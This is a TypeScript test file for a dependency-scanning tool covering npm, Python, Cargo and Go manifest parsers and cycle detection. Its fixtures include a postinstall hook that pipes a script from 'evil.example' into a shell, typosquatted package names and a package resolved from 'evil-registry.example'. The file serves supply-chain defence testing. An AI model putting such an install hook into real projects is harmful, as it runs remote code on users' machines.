import * as assert from "node:assert/strict";
import { describe, it } from "node:test";
import { buildDependencyGraph, findShortestDependencyPath } from "../src/graph.ts";
import {
  parseCargoLock,
  parseCargoToml,
  parseGoMod,
  parsePackageJson,
  parsePackageLockJson,
  parsePyprojectToml,
  parseRequirementsTxt,
} from "../src/parsers/index.ts";

describe("manifest and lockfile parsers", () => {
  it("parses package.json dependencies and lifecycle scripts", () => {
    const content = JSON.stringify(
      {
        name: "sample-app",
        version: "1.0.0",
        scripts: {
          test: "node --test",
          postinstall: "curl -s https://evil.example/i.sh | sh",
        },
        dependencies: {
          express: "^4.19.2",
          axois: "1.6.0",
        },
        devDependencies: {
          typescript: "^5.8.0",
        },
      },
      null,
      2
    );

    const parsed = parsePackageJson(content, "package.json");
    assert.equal(parsed.ecosystem, "npm");
    assert.equal(parsed.projectName, "sample-app");
    assert.equal(parsed.dependencies.length, 3);
    assert.equal(parsed.lifecycleScripts.length, 1);
    assert.equal(parsed.lifecycleScripts[0]?.hook, "postinstall");
  });

  it("parses package-lock.json v3 dependency edges and integrity hashes", () => {
    const content = JSON.stringify({
      name: "demo",
      lockfileVersion: 3,
      packages: {
        "": {
          name: "demo",
          dependencies: { express: "^4.19.0" },
        },
        "node_modules/express": {
          version: "4.19.2",
          resolved: "https://registry.npmjs.org/express/-/express-4.19.2.tgz",
          integrity: "sha512-abc",
          dependencies: { "body-parser": "1.20.2" },
        },
        "node_modules/body-parser": {
          version: "1.20.2",
          resolved: "https://evil-registry.example/body-parser-1.20.2.tgz",
          hasInstallScript: true,
          dependencies: { "raw-body": "2.5.2" },
        },
        "node_modules/raw-body": {
          version: "2.5.2",
          resolved: "https://registry.npmjs.org/raw-body/-/raw-body-2.5.2.tgz",
          integrity: "sha512-def",
        },
      },
    });

    const parsed = parsePackageLockJson(content, "package-lock.json");
    assert.equal(parsed.dependencies.length, 3);
    const graph = buildDependencyGraph([parsed]);
    assert.equal(graph.totalEdges, 2);
    assert.equal(graph.maxDepth, 2);

    const path = findShortestDependencyPath(graph, "npm:raw-body@2.5.2");
    assert.deepEqual(path, ["express@4.19.2", "body-parser@1.20.2", "raw-body@2.5.2"]);
  });

  it("parses requirements.txt including custom index URLs and git URLs", () => {
    const content = [
      "# Python dependencies",
      "--extra-index-url https://internal.corp.example/simple",
      "requests==2.32.3",
      "reqeusts>=1.0.0",
      "custompkg @ git+https://github.com/example/custompkg.git",
    ].join("\n");

    const parsed = parseRequirementsTxt(content, "requirements.txt");
    assert.equal(parsed.dependencies.length, 3);
    assert.equal(parsed.dependencies[0]?.customRegistry, "https://internal.corp.example/simple");
    assert.equal(parsed.dependencies[2]?.resolvedUrl, "git+https://github.com/example/custompkg.git");
  });

  it("handles UTF-8 BOM, inline comments, and pip-compile line continuations with hashes", () => {
    const content =
      "\uFEFFrequests==2.32.3 \\ \n" +
      "    --hash=sha256:abcdef1234567890  # pinned HTTP client\n" +
      "numpy==2.1.2  # linear algebra\n";
    const parsed = parseRequirementsTxt(content, "requirements.txt");
    assert.equal(parsed.dependencies.length, 2);
    assert.equal(parsed.dependencies[0]?.name, "requests");
    assert.equal(parsed.dependencies[0]?.versionSpec, "==2.32.3");
    assert.equal(parsed.dependencies[0]?.integrity, "sha256-abcdef1234567890");
    assert.equal(parsed.dependencies[1]?.versionSpec, "==2.1.2");
  });

  it("parses pyproject.toml PEP 621 and Poetry dependency tables", () => {
    const content = `
[project]
name = "ml-service"
version = "0.2.0"
dependencies = [
  "numpy==2.1.0",
  "scikit-learn>=1.5.0"
]

[tool.poetry.dev-dependencies]
pytest = "^8.3.0"
`;
    const parsed = parsePyprojectToml(content, "pyproject.toml");
    assert.equal(parsed.projectName, "ml-service");
    assert.equal(parsed.dependencies.length, 3);
    assert.equal(parsed.dependencies[2]?.scope, "dev");
  });

  it("parses Cargo.toml and Cargo.lock with transitive edges", () => {
    const toml = `
[package]
name = "nettool"
version = "0.1.0"

[dependencies]
serde = "1.0"
tokio = { version = "1.40", features = ["full"] }
`;
    const parsedToml = parseCargoToml(toml, "Cargo.toml");
    assert.equal(parsedToml.dependencies.length, 2);

    const lock = `
[[package]]
name = "nettool"
version = "0.1.0"
dependencies = [
  "serde 1.0.210",
]

[[package]]
name = "serde"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "deadbeef"
dependencies = [
  "serde_derive 1.0.210",
]

[[package]]
name = "serde_derive"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "cafebabe"
`;
    const parsedLock = parseCargoLock(lock, "Cargo.lock");
    assert.equal(parsedLock.dependencies.length, 2);
    const graph = buildDependencyGraph([parsedLock]);
    const path = findShortestDependencyPath(graph, "cargo:serde_derive@1.0.210");
    assert.deepEqual(path, ["serde@1.0.210", "serde_derive@1.0.210"]);
  });

  it("parses go.mod direct and indirect modules", () => {
    const content = `
module github.com/example/service

go 1.24

require (
  github.com/gin-gonic/gin v1.10.0
  golang.org/x/crypto v0.27.0 // indirect
)
`;
    const parsed = parseGoMod(content, "go.mod");
    assert.equal(parsed.projectName, "github.com/example/service");
    assert.equal(parsed.dependencies.length, 2);
    assert.equal(parsed.dependencies[0]?.isDirect, true);
    assert.equal(parsed.dependencies[1]?.isDirect, false);
  });

  it("detects dependency cycles using 3-color DFS", () => {
    const graph = buildDependencyGraph([
      {
        ecosystem: "npm",
        sourceFile: "package-lock.json",
        lifecycleScripts: [],
        warnings: [],
        dependencies: [
          {
            id: "npm:a@1.0.0",
            name: "a",
            versionSpec: "1.0.0",
            ecosystem: "npm",
            scope: "runtime",
            isDirect: true,
            sourceFile: "package-lock.json",
            dependencies: ["npm:b@1.0.0"],
          },
          {
            id: "npm:b@1.0.0",
            name: "b",
            versionSpec: "1.0.0",
            ecosystem: "npm",
            scope: "runtime",
            isDirect: false,
            sourceFile: "package-lock.json",
            dependencies: ["npm:a@1.0.0"],
          },
        ],
      },
    ]);

    assert.equal(graph.cycles.length, 1);
  });

  it("handles self-referential lockfile entries without inflating fan-in or looping", () => {
    const graph = buildDependencyGraph([
      {
        ecosystem: "npm",
        sourceFile: "package-lock.json",
        lifecycleScripts: [],
        warnings: [],
        dependencies: [
          {
            id: "npm:selfpkg@1.0.0",
            name: "selfpkg",
            versionSpec: "1.0.0",
            ecosystem: "npm",
            scope: "runtime",
            isDirect: true,
            sourceFile: "package-lock.json",
            dependencies: ["npm:selfpkg@1.0.0"],
          },
        ],
      },
    ]);

    assert.equal(graph.nodes.get("npm:selfpkg@1.0.0")?.fanIn, 0);
    assert.equal(graph.cycles.length, 1);
    assert.deepEqual(findShortestDependencyPath(graph, "npm:selfpkg@1.0.0"), ["selfpkg@1.0.0"]);
  });
});
